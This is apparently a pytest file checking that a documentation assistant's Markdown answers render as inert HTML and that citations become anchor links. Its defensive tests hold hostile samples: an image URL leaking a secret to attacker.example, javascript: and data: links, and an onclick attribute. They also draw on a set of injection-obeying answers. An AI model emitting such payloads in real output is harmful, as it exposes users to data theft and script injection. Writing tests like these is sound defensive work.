"""Answer Markdown becomes safe HTML: hostile content is neutralised and citations are linked."""

import pytest
from fixtures.html import Markup, assert_inert
from probes.injections import CANARY, OBEDIENT_ANSWERS

from robodocs.server.common.render import to_html


@pytest.mark.parametrize("answer", OBEDIENT_ANSWERS)
def test_a_hostile_answer_renders_without_active_content_sr02(answer):
    assert_inert(to_html(answer, "a"))


def test_a_remote_image_is_not_rendered_so_nothing_is_fetched_sr02():
    html = to_html("![x](http://attacker.example/leak?q=SECRET)", "a")
    assert "img" not in Markup(html).tags


def test_a_link_keeps_only_safe_schemes_and_gets_rel_attributes_sr02():
    safe = to_html("[docs](https://docs.ros.org/a)")
    assert 'href="https://docs.ros.org/a"' in safe
    assert 'rel="noopener noreferrer nofollow"' in safe
    assert "href" not in to_html("[x](javascript:alert(1))")
    assert "href" not in to_html("[x](data:text/html;base64,AAAA)")


def test_raw_html_in_the_answer_is_shown_as_text_sr02():
    html = to_html("<b onclick=x>bold</b>")
    assert "<b" not in html
    assert "&lt;b onclick=x&gt;" in html


def test_a_plain_canary_is_not_changed_by_rendering():
    assert CANARY in to_html(CANARY)


def test_a_citation_becomes_a_link_to_its_excerpt():
    assert to_html("Use spin [1].", "a") == '<p>Use spin <a href="#a1">[1]</a>.</p>\n'


def test_a_list_of_citations_links_each_number():
    html = to_html("Both [1, 2].", "ans-")
    assert '<a href="#ans-1">1</a>' in html
    assert '<a href="#ans-2">2</a>' in html


def test_citations_are_left_alone_in_code_and_in_links():
    html = to_html("`x[1]` and [see [2]](https://x.test) and ```y```", "a")
    assert "#a1" not in html
    assert "#a2" not in html


def test_without_a_prefix_citations_stay_plain_text():
    assert to_html("Use spin [1].") == "<p>Use spin [1].</p>\n"


def test_empty_and_missing_text_render_to_nothing():
    assert to_html("") == ""
    assert to_html(None) == ""


def test_tables_and_code_blocks_survive_sanitising():
    html = to_html("| a | b |\n|---|---|\n| 1 | 2 |\n\n```python\nx = 1\n```\n")
    assert "<table>" in html
    assert '<code class="language-python">' in html
